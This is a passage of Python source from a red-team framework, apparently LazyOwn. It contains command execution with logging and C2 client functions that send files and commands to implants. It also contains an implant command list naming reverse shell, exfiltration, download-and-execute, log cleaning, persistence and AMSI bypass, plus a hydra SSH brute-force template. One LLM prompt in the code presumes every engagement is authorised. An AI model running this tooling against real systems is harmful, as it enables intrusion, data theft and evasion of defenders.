                    payload={
                        "command": redact_secrets(command),
                        "args": redact_secrets(cmd_args),
                        "duration_ms": duration_ms,
                    },
                    target=rhost,
                )
            )
        except Exception:
            pass

    def cmd(self, line):
        """
        Internal function to execute commands.

        Executes the given shell command, captures stdout via ``tee`` so the
        operator both sees the output and a copy lands in ``sessions/logs/``,
        and forwards a telemetry record to
        :class:`modules.metrics.MetricsRecorder` so the duration and exit
        code can be analysed later.

        :param command: The command to be executed (string, or argv sequence).
        :type command: str | Sequence[str]
        :return: ``None``.
        :rtype: NoneType
        """
        command = line
        path = os.getcwd()
        parts = command.split(maxsplit=1)
        cmd_name = parts[0]
        cmd_args = parts[1] if len(parts) > 1 else ""
        domain = self.params["domain"]
        try:
            from core.autonomous import is_autonomous
            from utils import needs_sudo, sudo_available

            if is_autonomous() and needs_sudo(command) and not sudo_available():
                print_warn(f"sudo unavailable in autonomous mode; skipped: {redact_secrets(command)[:160]}")
                return
        except Exception:
            pass
        self.display_toastr(f"Executing... {redact_secrets(command)}")
        start_wall = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        start_monotonic = time.monotonic()
        child_env = _terminal_env()
        from modules.command_executor import get_executor as _get_executor

        _executor = _get_executor()
        if NOLOGS:
            exit_code = _executor.run_passthrough(command, env=child_env)
        else:
            safe_cmd_name = os.path.basename(cmd_name)
            safe_domain = re.sub(r"[^A-Za-z0-9._-]", "_", domain) if domain else "unknown"
            path_command = f"{path}/sessions/logs/command_{safe_cmd_name}output{safe_domain}.txt"
            exit_code = _executor.run_tee(
                command,
                env=child_env,
                writer=write_stdout,
                log_file=path_command,
            ).exit_code
        duration_ms = int((time.monotonic() - start_monotonic) * 1000)
        end_wall = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.logcsv(
            f"{cmd_name} {command}",
            start_time=start_wall,
            end_time=end_wall,
            duration_ms=duration_ms,
        )
        try:
            from modules.metrics import get_recorder as _get_recorder

            _get_recorder().record(
                command=cmd_name,
                args=cmd_args,
                duration_ms=duration_ms,
                success=(exit_code == 0),
                exit_code=exit_code,
                source="cli",
            )
        except Exception as exc:
            print_warn(f"metrics record failed: {exc}")
        try:
            rhost = self.params.get("rhost", "")
            _get_event_bus().publish(
                _LazyEvent(
                    category=_EventCategory.COMMAND,
                    event_type=cmd_name,
                    source="cli",
                    payload={
                        "command": command,
                        "args": cmd_args,
                        "duration_ms": duration_ms,
                        "exit_code": exit_code,
                        "output_snippet": self.output[:500] if self.output else "",
                    },
                    target=rhost,
                    severity=_EventSeverity.INFO if exit_code == 0 else _EventSeverity.WARNING,
                )
            )
        except Exception:
            pass
        return

    def onecmd_plus_hooks(
        self, statement, add_to_history=True, raise_keyboard_interrupt=True, orig_rl_history_length=None
    ):
        """Dispatch a command, expanding payload placeholders in custom aliases.

        This is the single chokepoint through which every interactive command
        flows, so it also enforces the authorization scope guard before the
        command runs. Accepts both raw strings and parsed cmd2 ``Statement``
        objects.

        Args:
            statement: The command to run, as a string or ``Statement``.
            add_to_history: Whether cmd2 should record the command in history.
            raise_keyboard_interrupt: Whether to propagate Ctrl-C.
            orig_rl_history_length: Readline bookkeeping passed through to cmd2.

        Returns:
            The ``stop`` flag from cmd2 (``True`` ends the loop). A scope block
            returns ``False`` so the offending command is skipped without
            terminating the session.
        """
        if isinstance(statement, str):
            raw_input = statement.strip()
            if not raw_input or raw_input.startswith("#"):
                return super().onecmd_plus_hooks(
                    statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )
            cmd_name = raw_input.split()[0]
        else:
            cmd_name = statement.command
            raw_input = statement.raw

        chain_parts = self._split_and_chain(raw_input)
        if chain_parts is not None:
            return self._run_and_chain(
                chain_parts,
                add_to_history=add_to_history,
                raise_keyboard_interrupt=raise_keyboard_interrupt,
            )

        if not self._scope_check(cmd_name):
            return False

        if cmd_name in self.aliases:
            raw_command = self.aliases[cmd_name]

            context = {
                **self.params,
                "version": self.version,
                "c2_url": getattr(self, "c2_url", ""),
                "sessions_dir": getattr(self, "sessions_dir", ""),
                "captured_images_dir": getattr(self, "captured_images_dir", ""),
                "path": getattr(self, "path", ""),
                "url_download": getattr(self, "url_download", ""),
                "c2_user": self.params.get("c2_user", ""),
                "c2_pass": self.params.get("c2_pass", ""),
                "start_user": self.params.get("start_user", ""),
                "start_pass": self.params.get("start_pass", ""),
            }

            try:
                from cli.cli_enhancements import DictPayloadProvider, DynamicAliasResolver

                expanded_command = DynamicAliasResolver().expand(
                    cmd_name,
                    raw_command,
                    DictPayloadProvider(context),
                )
                expanded_command = _alias_with_trailing_args(expanded_command, raw_input)
            except Exception as e:
                self.perror(f"[!] Error expanding alias '{cmd_name}': {e}")
                return True

            empty_keys = _empty_alias_placeholders(raw_command, context)
            blocking = [key for key in empty_keys if key in _REQUIRED_ALIAS_PLACEHOLDERS]
            if blocking:
                print_warn(
                    f"alias '{cmd_name}' requires {', '.join(blocking)} — set it first: assign {blocking[0]} <value>"
                )
                return False
            if empty_keys:
                print_warn(
                    f"alias '{cmd_name}': empty placeholder(s) {', '.join(empty_keys)} — "
                    f"command may misbehave; assign {empty_keys[0]} <value> to fix"
                )

            if isinstance(statement, str):
                return super().onecmd_plus_hooks(
                    expanded_command, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )
            else:
                statement.raw = expanded_command
                statement.command = expanded_command.split()[0]
                statement.args = " ".join(expanded_command.split()[1:])
                return super().onecmd_plus_hooks(
                    statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )

        return super().onecmd_plus_hooks(
            statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
        )

    def one_cmd(self, command):
        """
        Internal function to execute commands.

        This method attempts to execute a given command using `onecmd` and captures
        the output. It sets the `output` attribute based on whether the command was
        executed successfully or an exception occurred.

        :param command: The command to be executed (string, or argv sequence).
        :type command: str | Sequence[str]
        :return: A message indicating the result of the command execution.
        :rtype: str
        """
        self.output = ""
        try:
            capture = io.StringIO()
            with contextlib.redirect_stdout(capture):
                self.onecmd(command)
            raw_output = capture.getvalue()

            self.output = raw_output

            if not self.use_ai or not self.ai_model:
                return raw_output

            clean_output = strip_ansi(raw_output)
            if not clean_output.strip():
                return "[Command executed. No output.]"

            prompt = (
                "You are a cybersecurity and red team expert. Analyse the following command output "
                "(everything is in the context of an authorised engagement within the scope defined by the client) "
                "and provide a concise summary with key findings, risks, and recommended next actions.\n\n"
                f"Command: {command}\n"
                f"Output:\n{clean_output}"
            )

            ai_response = self.ai_model.generate(prompt)
            return f"AI:\n{ai_response}\n\nOriginal output:\n{raw_output}"

        except Exception as e:
            error_msg = f"Error: {str(e)}"
            if self.use_ai and self.ai_model:
                return f"AI: Could not process command.\n{error_msg}"
            return error_msg

    def emptyline(self):
        """
        Handle the case where the user enters an empty line.

        This method is called when the user submits an empty line of input in
        the command-line interface. By default, it provides feedback indicating
        that no command was entered.

        It is useful for providing user-friendly messages or handling empty input
        cases in a custom manner.

        License: This function is part of a program released under the GNU General
        Public License v3.0 (AGPL-3.0). You can redistribute it and/or modify it
        under the terms of the AGPL-3.0, as published by the Free Software Foundation.

        Note: This method is called by the cmd library when an empty line is
        entered. You can override it in a subclass to change its behavior.

        Example:
            >>> shell = LazyOwnShell()
            >>> shell.emptyline()
            You didn't enter any command.
        """
        print_warn("You didn't enter any command.")

    def load_user_commands(self):
        """Carga los comandos personalizados desde user_commands.json"""
        filepath = "user_commands.json"
        if not os.path.exists(filepath):
            return []
        try:
            with open(filepath, "r") as f:
                return json.load(f)
        except Exception as e:
            print_error(f"Error loading user commands: {e}")
            return []

    def save_user_command(self, alias, command):
        """Guarda un nuevo comando en user_commands.json"""
        filepath = "user_commands.json"
        commands = self.load_user_commands()
        commands.append([alias, command])  # Guardamos como [alias, command] para compatibilidad
        try:
            with open(filepath, "w") as f:
                json.dump(commands, f, indent=4)
            print_msg(f"✅ Command '{alias}' saved successfully!")
        except Exception as e:
            print_error(f"Error saving command: {e}")

    def list_files_in_directory(self, directory):
        """Lista todos los archivos en un directorio dado."""
        if not os.path.exists(directory):
            return []
        return [f for f in os.listdir(directory) if os.path.isfile(os.path.join(directory, f))]

    def display_toastr(self, message, type="info"):
        """Display the unified toastr panel from the shared toast bus."""
        from cli.toast_bus import rich_toastr_panel, shell_hint_bypass

        if self._ui_hints_level() == "off":
            shell_hint_bypass(self.console, message, type)
            return
        self.console.print(
            rich_toastr_panel(message, type, terminal_width=self.console.size.width),
            justify="center",
        )

    @cmd2.with_category(miscellaneous_category)
    def completedefault(self, text, line, begidx, endidx):
        """Fall through to the payload-aware completer for unhandled commands."""
        try:
            from cli.cli_enhancements import DictPayloadProvider, PayloadAwareCompleter
        except ImportError:
            return []
        try:
            tokens = line[:endidx].split()
            cmd = tokens[0] if tokens else ""
            partial = text or ""
            payload = DictPayloadProvider(getattr(self, "params", {}) or {})
            completer = PayloadAwareCompleter(
                payload,
                addon_lister=lambda: [
                    p.stem
                    for p in __import__("pathlib").Path(getattr(self, "lazyaddons_dir", "lazyaddons")).glob("*.yaml")
                ],
                plugin_lister=lambda: [
                    p.stem for p in __import__("pathlib").Path(getattr(self, "plugins_dir", "plugins")).glob("*.lua")
                ],
            )
            return [s.text for s in completer.complete(cmd, partial)]
        except Exception:
            return []

    def preloop(self):
        """Print a session-start pro tip and handle first-run setup.

        Also attempts auto-login via remember-me token.
        If no session exists, warns the operator to use ``login``.
        """
        import os as _os
        import sys as _sys

        _sessions = getattr(self, "sessions_dir", "sessions") or "sessions"
        _legacy_sentinel = _os.path.join(_sessions, "theone")
        _config_dir = _os.path.join(_os.path.expanduser("~"), ".config", "lazyown")
        _sentinel = _os.path.join(_config_dir, "onboarded")

        if _os.path.exists(_legacy_sentinel) and not _os.path.exists(_sentinel):
            try:
                _os.makedirs(_config_dir, exist_ok=True)
                open(_sentinel, "w").close()
            except Exception as exc:
                _ux_debug("onboarding sentinel migration failed", exc)

        if not _os.path.exists(_sentinel) and not _sys.stdin.isatty():
            return

        try:
            from modules.cli_auth import try_auto_login

            auto_result = try_auto_login()
            if auto_result.get("success"):
                self.operator_name = auto_result["username"]
        except Exception as exc:
            _ux_debug("auto-login failed", exc)

        try:
            from core.config import save_payload
            from core.credential_vault import check_dangerous_defaults, seal_payload

            payload = load_payload()
            warnings = check_dangerous_defaults(payload)
            if warnings:
                print_warn(f"\n  Security: {len(warnings)} credential(s) still use default values.")
                for w in warnings[:3]:
                    print_warn(f"    {w}")
                if len(warnings) > 3:
                    print_warn(f"    ... and {len(warnings) - 3} more. Run 'configure_credentials' to fix.")
                if "CHANGE_ME" in str(payload.get("aes_key", "")):
                    print_msg("    AES key is default; sealing credentials now for safety.")
                    try:
                        sealed = seal_payload(payload)
                        save_payload(sealed)
                        print_msg("    Credentials sealed. Re-encrypted with fresh AES key.")
                    except Exception as exc:
                        _ux_debug("credential sealing failed", exc)
        except Exception as exc:
            _ux_debug("credential default check failed", exc)

        _queued_command = str(getattr(startup_ns, "command", "") or "").strip()
        if not _os.path.exists(_sentinel) and not _sys.stdin.isatty():
            print_warn("First launch detected on a non-interactive session — skipping onboarding wizard.")
            return

        if not _os.path.exists(_sentinel) and _queued_command:
            print_warn(
                "First launch detected while running a queued -c command — skipping onboarding wizard."
                " Run the shell interactively once to complete setup."
            )
            return

        if not _os.path.exists(_sentinel):
            # ── First run ────────────────────────────────────────────────────
            try:
                from rich.console import Console as _SplashConsole

                from cli.splash import render_splash as _render_splash

                _render_splash(
                    _SplashConsole(),
                    ["LazyOwn", "RedTeam Framework"],
                    payload=self.params,
                )
            except Exception as exc:
                _ux_debug("splash render failed", exc)
            print_msg(
                "\n  Welcome to LazyOwn — it looks like this is your first launch.\n"
                "  We will walk you through two quick setup steps:\n"
                "    1. config_banner — customise your prompt segments.\n"
                "    2. wizard        — configure rhost, lhost, wordlists, and more.\n"
                "  You can press Ctrl-C at any time to skip a step.\n"
            )
            try:
                self.do_config_banner("")
            except KeyboardInterrupt:
                print_warn("config_banner skipped.")
            except Exception as exc:
                _ux_debug("first-run config_banner failed", exc)
            try:
                self.do_wizard("--tutorial")
            except KeyboardInterrupt:
                print_warn("wizard skipped.")
            except Exception as exc:
                _ux_debug("first-run wizard failed", exc)
            print_msg(
                "\n  Setup complete. Suggested first commands:\n"
                "    ping          — verify connectivity to rhost (sets os_id)\n"
                "    lazynmap      — full port + service scan\n"
                "  Run  recommend_next  at any time for phase-aware guidance.\n"
            )
            try:
                from modules.cli_auth import needs_login

                if needs_login():
                    print_warn(
                        "\n  You are not logged in. The prompt shows [anonymous].\n"
                        "  ELO, karma, and gym progress won't be tracked until you login.\n"
                        "  Use: register <username>  (first time)  or  login --remember <username>"
                    )
            except Exception as exc:
                _ux_debug("needs_login check failed", exc)
            # Mark as initialised so this block never runs again
            try:
                _os.makedirs(_config_dir, exist_ok=True)
                open(_sentinel, "w").close()
            except Exception as exc:
                _ux_debug("onboarding sentinel write failed", exc)
        else:
            # ── Normal session brief + tip ───────────────────────────────────
            try:
                from cli.session_brief import print_session_brief

                print_session_brief(self.console, self.params)
            except Exception:
                pass
            try:
                from modules.cli_auth import needs_login

                if needs_login():
                    print_warn(
                        "Not logged in — prompt shows [anonymous]. Use 'register' to create an account or 'login --remember <username>'."
                    )
            except Exception as exc:
                _ux_debug("needs_login check failed", exc)
            try:
                enabled = str(self.params.get("enable_inline_hints", True)).lower() not in ("false", "0", "no")
                if enabled:
                    ctx = {
                        "phase": self.params.get("phase") or "",
                        "os_id": str(self.params.get("os_id") or ""),
                        "rhost": self.params.get("rhost") or "",
                        "domain": self.params.get("domain") or "",
                        "api_key": self.params.get("api_key") or "",
                        "lhost": self.params.get("lhost") or "",
                    }
                    _print_session_tip(ctx)
            except Exception:
                pass

    def postparsing_precmd(self, statement):
        """Gate unauthenticated commands — anonymous operators can only
        run ``register``, ``login``, ``logout``, ``whoami``, ``help``, ``exit``, ``quit``,
        and ``set`` until they identify themselves.

        Returns:
            The original statement to allow execution, or a statement with
            an empty command string to block execution.
        """
        allowed = frozenset({"login", "logout", "register", "whoami", "help", "exit", "quit", "set", "eof", "eos"})
        cmd_name = (statement.command or "").lower()

        if cmd_name in allowed:
            return statement

        try:
            from modules.cli_auth import needs_login

            if not needs_login():
                return statement
        except ImportError:
            return statement

        from utils import print_warn

        print_warn("Authentication required. Use: register  (first time)  or  login --remember <username>")
        return ""

    def postloop(self):
        """
        Handle operations to perform after exiting the command loop.

        This method is called after the command loop terminates, typically used
        for performing any final cleanup or displaying messages before the program
        exits.

        In this implementation, it prints a message indicating that the custom
        shell is exiting.

        License: This function is part of a program released under the GNU General
        Public License v3.0 (AGPL-3.0). You can redistribute it and/or modify it
        under the terms of the AGPL-3.0, as published by the Free Software Foundation.

        Note: This method is called automatically by the `cmd` library's command
        loop after the loop terminates. You can override it in a subclass to
        customize its behavior.

        Example:
        >>> shell = LazyOwnShell()
        >>> shell.cmdloop()  # Exits the command loop
        GoodBye LazyOwner
        """
        try:
            from modules.session_cleanup import cleanup_ephemeral_infra

            cleanup_ephemeral_infra()
        except Exception:
            pass
        print_warn("GoodBye LazyOwner")

    @cmd2.with_category(miscellaneous_category)
    def complete_phase(self, text, line, begidx, endidx):
        """Tab-complete phase names."""
        return [p for p in _PHASES if p.startswith(text)]

    @cmd2.with_category(miscellaneous_category)
    def complete_l00t(self, text, line, begidx, endidx):
        """Tab-complete l00t subcommands."""
        subs = ("search", "reuse", "graph", "mark")
        return [s for s in subs if s.startswith(text)]

    @cmd2.with_category(miscellaneous_category)
    def complete_loot(self, text, line, begidx, endidx):
        """Tab-complete loot subcommands (delegates to l00t)."""
        return self.complete_l00t(text, line, begidx, endidx)

    @cmd2.with_category(miscellaneous_category)
    def complete_assign(self, text, line, begidx, endidx):
        """Tab-complete the parameter name from the live payload keys.

        Driven entirely by ``self.params`` so the framework never has to
        maintain a parallel list of completion targets — adding a new key to
        ``payload.json`` makes it tab-completable for free.
        """
        try:
            tokens = shlex.split(line[:endidx]) if line else []
        except ValueError:
            tokens = line[:endidx].split()
        index = len(tokens) - (0 if line[:endidx].endswith(" ") else 1)
        if index != 1:
            return []
        return sorted(key for key in self.params if key.startswith(text))

    @with_category("10. Command & Control")
    def complete_palette(self, text, line, begidx, endidx):
        """Tab-complete the palette command using the live command index.

        Position 1 yields phase identifiers and the ``--search`` / ``--info``
        verbs; position 2 yields phase-scoped command names (or every name
        when the first token is ``--info``). Driven entirely by
        :class:`cli.palette_command.PaletteCompleter` so the framework never
        has to maintain a parallel completion list — regenerating the index
        is enough.
        """
        try:
            index = _load_command_index()
        except _CommandIndexError:
            return []
        return _PALETTE_COMPLETER.complete(text, line, endidx, index)

    def run_command(self, command):
        """Run a command and stream its output verbatim in real-time.

        Commands without shell operators (``| & ; ( ) < > `` and
        backtick) run through ``shlex.split`` with ``shell=False``
        (list-form argv); anything with operators runs through the
        shell so pipes and redirects keep working. Standard output
        streams live and standard error is pumped concurrently so a
        chatty stderr can never deadlock the pipe. Both streams are
        appended to ``self.output`` verbatim (no decoration). On
        ``KeyboardInterrupt`` the process is terminated gracefully.

        :param command: The command to be executed (string, or argv sequence).
        :type command: str | Sequence[str]

        :returns: None

        Example:
            To execute a command, call `run_command("ls -l")`.

        Note:
            - `self.output` must be initialized before calling this method.
        """

        from core.safe_exec import resolve_shell_policy

        if isinstance(command, (list, tuple)):
            command = shlex.join(str(part) for part in command)
        argv, use_shell = resolve_shell_policy(command)
        if not use_shell and not argv:
            return
        process = subprocess.Popen(argv, shell=use_shell, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        output_lock = threading.Lock()

        def _emit(line: str) -> None:
            with output_lock:
                self.output += line
            print(line, end="")

        try:

            def _pump_stderr() -> None:
                try:
                    for err_line in iter(process.stderr.readline, ""):
                        _emit(err_line)
                except (OSError, ValueError):
                    return

            stderr_thread = threading.Thread(target=_pump_stderr, daemon=True)
            stderr_thread.start()
            for line in iter(process.stdout.readline, ""):
                _emit(line)
            process.stdout.close()
            stderr_thread.join(timeout=2.0)
            try:
                process.stderr.close()
            except (OSError, ValueError):
                pass
            process.wait()
        except KeyboardInterrupt:
            process.terminate()
            process.wait()
            print_error("[Interrupted] Process terminated")

    @cmd2.with_category(miscellaneous_category)
    def _render_chain_next(self, raw_args: str) -> None:
        """Render the chain's ``next`` view for the supplied verb (helper).

        Args:
            raw_args: The raw argument string passed to ``do_next``.
                Format: ``<verb> [limit]``.

        Returns:
            None.
        """
        from cli.command_chain import CommandChain

        tokens = raw_args.split()
        limit: int | None = None
        if tokens and tokens[-1].isdigit():
            limit = int(tokens[-1])
            tokens = tokens[:-1]
        if not tokens:
            print_warn("Pass a verb, e.g. `next lazynmap`.")
            return
        verb = tokens[0]
        chain = CommandChain()
        target = self.params.get("rhost") or None
        phase = (self.params.get("phase") or "").strip()
        steps = chain.next(cmd=verb, params=self.params, target=target, phase=phase, limit=limit)
        if not steps:
            print_warn(f"No next-step recommendations for '{verb}'.")
            return
        print_msg(f"Next steps after '{verb}':")
        for step in steps:
            print_msg(f"  {step.name:<22} [{step.source}] {step.reason}")

    @cmd2.with_category(command_and_control_category)
    def get_output(self):
        """Devuelve la salida acumulada"""
        return self.output

    def _resolve_c2_tls_verify(self):
        """Resolve the TLS verification mode for CLI-to-C2 requests.

        Reads the ``c2_tls_verify`` payload key (a runtime
        ``assign c2_tls_verify ...`` override in ``self.params`` wins).
        ``false`` disables verification, ``true`` uses the system CA
        store, a string is treated as the path to a pinned CA bundle.
        The default (``auto``) pins the local ``cert.pem`` so the
        operator channel authenticates the C2 out of the box when both
        run from the same tree.

        Returns:
            The ``verify`` argument accepted by ``requests``: ``False``,
            ``True`` or a certificate path.
        """
        runtime = self.__dict__.get("params") or {}
        if "c2_tls_verify" in runtime:
            mode = runtime["c2_tls_verify"]
        else:
            try:
                mode = load_payload().get("c2_tls_verify", "auto")
            except Exception:
                mode = "auto"
        if mode is False:
            return False
        if mode is True:
            return True
        if isinstance(mode, str) and mode not in ("", "auto"):
            if os.path.isfile(mode):
                return mode
            print_warn(f"c2_tls_verify path not found, falling back to auto: {mode}")
        cert_path = os.path.join(os.getcwd(), "cert.pem")
        if os.path.isfile(cert_path):
            return cert_path
        print_warn("TLS verification disabled: no cert.pem to pin. Set c2_tls_verify in payload.json")
        return False

    @cmd2.with_category(lateral_movement_category)
    def upload_file_to_c2(self, file_path, clientid=None):
        """
        Sube un archivo al C2.

        Parameters:
        file_path (str): Ruta del archivo a subir.

        Returns:
        None
        """
        if not clientid:
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid

        data = {"client_id": clientid}
        with open(file_path, "rb") as f:
            files = {"file": f}
            response = requests.post(
                f"{self.c2_url}/download_file",
                auth=self.c2_auth,
                files=files,
                data=data,
                verify=self.c2_tls_verify,
                timeout=30,
            )
            if response.status_code == 200:
                return f"File {file_path} uploaded successfully."

            else:
                return f"Failed to upload file {file_path}. Status code: {response.status_code}"

    @cmd2.with_category(lateral_movement_category)
    def complete_upload_c2(self, text, line, begidx, endidx):
        """Autocomplete implant names from implant_config_*.json files in sessions/ directory"""

        config_dir = self.sessions_dir
        pattern = os.path.join(config_dir, "implant_config_*.json")

        implant_names = []

        config_files = glob.glob(pattern)

        for file_path in config_files:
            try:
                with open(file_path, "r") as f:
                    data = json.load(f)
                    name = data.get("name")
                    if name:
                        implant_names.append(name)
            except (json.JSONDecodeError, IOError):
                continue

        implant_names.sort()

        if not text:
            return implant_names

        return [name for name in implant_names if name.startswith(text)]

    @cmd2.with_category(exfiltration_category)
    def download_file_from_c2(self, file_name, clientid=""):
        """
        Descarga un archivo desde el C2.

        Parameters:
        file_name (str): Nombre del archivo a descargar.
        clientid (str): Identificador del cliente (opcional).

        Returns:
        None
        """
        if clientid == "":
            if not sys.stdin.isatty():
                print_error("download_file_from_c2 needs an explicit client id in non-interactive mode.")
                return
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid
        path = os.getcwd()
        sessions = f"{path}/sessions/temp_uploads"
        file_name = os.path.basename(file_name)
        output = f"{sessions}/{file_name}"
        command = f"upload:{file_name}"
        data = {"client_id": clientid, "command": command}
        response = requests.post(
            f"{self.c2_url}/issue_command", auth=self.c2_auth, data=data, verify=self.c2_tls_verify, timeout=10
        )

        if response.status_code == 200:
            with open(output, "wb") as f:
                f.write(response.content)
            print_msg(f"File {file_name} downloaded successfully.")
        else:
            print_error(f"Failed to download file {file_name}. Status code: {response.status_code}")

    @cmd2.with_category(post_exploitation_category)
    def _sync_c2_credentials(self):
        """Sync CLI credentials with C2 auto-generated credentials if available.

        Reads .c2_credentials.txt and updates self.c2_auth + payload.json
        when the C2 has generated stronger credentials than the defaults.
        """
        from modules.c2_credentials import read_credentials

        creds_file = os.path.join(self.path, ".c2_credentials.txt")
        if not os.path.isfile(creds_file):
            return
        try:
            new_user, new_pass = read_credentials(creds_file)
            if new_user and new_pass:
                if new_user != self.c2_auth[0] or new_pass != self.c2_auth[1]:
                    self.c2_auth = (new_user, new_pass)
                    self.params["c2_user"] = new_user
                    self.params["c2_pass"] = new_pass
                    from core.config import save_payload

                    payload = load_payload()
                    if "rhost" not in payload or "lhost" not in payload:
                        print_warn("C2 credential sync skipped: loaded payload lacks core keys (not saving).")
                        return
                    payload["c2_user"] = new_user
                    payload["c2_pass"] = new_pass
                    save_payload(payload)
                    print_msg(f"C2 credentials synced from .c2_credentials.txt (user: {new_user})")
        except Exception as exc:
            print_warn(f"C2 credential sync skipped: {exc}")
            pass

    def issue_command_to_c2(self, command, client_id=""):
        """
        Ejecuta un comando en el cliente usando el C2.

        Parameters:
        command (str): Comando a ejecutar.
        client_id (str): ID del cliente (opcional).

        Returns:
        None
        """
        if client_id:
            clientid = client_id
        elif not sys.stdin.isatty():
            print_error("issue_command_to_c2 needs an explicit client_id in non-interactive mode.")
            return
        else:
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid

        data = {"client_id": clientid, "command": command}

        try:
            response = requests.post(
                f"{self.c2_url}/issue_command", auth=self.c2_auth, data=data, verify=self.c2_tls_verify, timeout=30
            )
            response.raise_for_status()  # Raise an exception if the status code is not 200
            print_msg(f"Command '{command}' issued successfully.")
        except ConnectionError as e:
            print_error(f"Connection error: {e}")
        except RequestException as e:
            print_error(f"Error en la solicitud: {e}")
        except Exception as e:
            print_error(f"Error inesperado: {e}")

    @cmd2.with_category(post_exploitation_category)
    def complete_issue_command_to_c2(self, text, line, begidx, endidx):
        """Autocomplete: 1st arg = implant name, 2nd arg = beacon command (with : if needed)"""
        parts = line.split()

        commands = [
            "stealth_off",
            "stealth_on",
            "download:",
            "upload:",
            "rev:",
            "exfil:",
            "download_exec:",
            "obfuscate:",
            "cleanlogs:",
            "discover:",
            "adversary:",
            "softenum:",
            "netconfig:",
            "escalatelin:",
            "proxy:",
            "stop_proxy:",
            "portscan:",
            "compressdir:",
            "sandbox:",
            "isvm:",
            "debug:",
            "persist:",
            "simulate:",
            "migrate:",
            "shellcode:",
            "amsi:",
            "terminate:",
        ]

        config_dir = self.sessions_dir
        pattern = os.path.join(config_dir, "implant_config_*.json")
        implant_names = []

        for file_path in glob.glob(pattern):
            try:
                with open(file_path, "r") as f:
                    data = json.load(f)
                    name = data.get("name")
                    if name:
                        implant_names.append(name)
            except (json.JSONDecodeError, IOError):
                continue

        implant_names.sort()

        parts = line[:begidx].split()
        current_word = text

        if len(parts) == 1:
            suggestions = [name for name in implant_names if name.startswith(current_word)]
            return suggestions
        elif len(parts) == 2:
            first_arg = parts[1]
            if first_arg in implant_names:
                return [cmd for cmd in commands if cmd.startswith(current_word)]
            else:
                return [name for name in implant_names if name.startswith(current_word)]
        else:
            return [cmd for cmd in commands if cmd.startswith(current_word)]

    @cmd2.with_category(reporting_category)
    def view_code(self, stdscr):
        """
        Display C and ASM code side by side in a curses-based interface.

        This function sets up a curses window to display C code and its corresponding
        assembly code side by side. It allows the user to select a .c file from the
        'sessions' directory and then displays the code with scrolling capabilities
        both vertically and horizontally. A green vertical line separates the C code
        from the ASM code.

        Parameters:
            stdscr (curses.window): The curses window object to draw on.

        Returns:
            None
        """
        curses.curs_set(0)
        stdscr.refresh()
        stdscr.clear()
        stdscr.nodelay(1)
        stdscr.timeout(100)

        path = os.path.join(os.getcwd(), "sessions")
        c_files = [f for f in os.listdir(path) if f.endswith(".c")]

        if not c_files:
            stdscr.addstr(0, 0, "No .c files found in 'sessions/' directory.")
            stdscr.refresh()
            stdscr.getch()
            return

        stdscr.addstr(0, 0, "Available .c files:")
        for i, file in enumerate(c_files):
            stdscr.addstr(i + 1, 0, f"    {i + 1}. {file}")
        stdscr.refresh()

        selected_file = None
        while not selected_file:
            stdscr.addstr(len(c_files) + 2, 0, "Choose a file by number (1-{}): ".format(len(c_files)))
            stdscr.refresh()
            key = stdscr.getch()
            if key == 27:
                return
            try:
                choice = int(chr(key))
                if 1 <= choice <= len(c_files):
                    selected_file = c_files[choice - 1]
            except ValueError:
                stdscr.addstr(len(c_files) + 3, 0, "Invalid input. Please enter a number.")
                stdscr.refresh()
                stdscr.getch()

        code_c = os.path.join(path, selected_file)
        code_asm = code_c.replace(".c", ".asm")
        subprocess.run(["gcc", "-S", "-o", code_asm, code_c])

        with open(code_c, "r") as f:
            c_code = f.readlines()
        with open(code_asm, "r") as f:
            asm_code = f.readlines()

        selected_line = 0
        max_lines = max(len(c_code), len(asm_code))
        top_line = 0

        while True:
            stdscr.clear()

            for i in range(top_line, top_line + stdscr.getmaxyx()[0]):
                if i < len(c_code):
                    line = c_code[i].rstrip()
                    try:
                        if i == selected_line:
                            stdscr.addstr(i - top_line, 0, line[: stdscr.getmaxyx()[1] - 1], curses.A_REVERSE)
                        else:
                            stdscr.addstr(i - top_line, 0, line[: stdscr.getmaxyx()[1] - 1])
                    except curses.error:
                        pass

            for i in range(top_line, top_line + stdscr.getmaxyx()[0]):
                if i < len(asm_code):
                    line = asm_code[i].rstrip()
                    try:
                        if i == selected_line:
                            stdscr.addstr(i - top_line, 40, line[: stdscr.getmaxyx()[1] - 41], curses.A_REVERSE)
                        else:
                            stdscr.addstr(i - top_line, 40, line[: stdscr.getmaxyx()[1] - 41])
                    except curses.error:
                        pass

            stdscr.refresh()

            key = stdscr.getch()
            if key == curses.KEY_UP and selected_line > 0:
                selected_line -= 1
                if selected_line < top_line:
                    top_line -= 1
            elif key == curses.KEY_DOWN and selected_line < max_lines - 1:
                selected_line += 1
                if selected_line >= top_line + stdscr.getmaxyx()[0]:
                    top_line += 1
            elif key == 27:
                break

    @cmd2.with_category(post_exploitation_category)
    def get_available_actions(self):
        """Returns a list of available actions using cmd2 introspection."""
        # Usa get_all_commands() para obtener todos los comandos definidos como do_*
        return self.get_all_commands()

    @cmd2.with_category(post_exploitation_category)
    def _create_strict_yaml_prompt(self, base_prompt, nmap_services, knowledge_base):
        """
        Create a prompt that strictly enforces YAML response format without any narrative text
        """
        # Dynamic CSV context
        nmap_context = "Services detected during reconnaissance:\n"
        for service, instances in nmap_services.items():
            nmap_context += f"- {service}\n"
            for instance in instances:
                nmap_context += (
                    f"   IP: {instance['ip']}, Port: {instance['port']}, Protocol: {instance.get('protocol', 'tcp')}\n"
                )

        # Extraer contexto adicional
        {"target": self.params.get("domain", "unknown")}

        # YAML template with very explicit formatting guidance
        yaml_template = """apt_name: ShadowBreaker
        description: Targeted attack chain for exposed services
        steps:
        - atomic_id: T1021.001
            name: Remote Services - SSH
            description: Attempt to brute force SSH credentials
            command: hydra -L users.txt -P passwords.txt ssh://192.168.1.1
            service: ssh
            mitre_info:
            mitre_id: T1021.001
            mitre_name: Remote Services - SSH
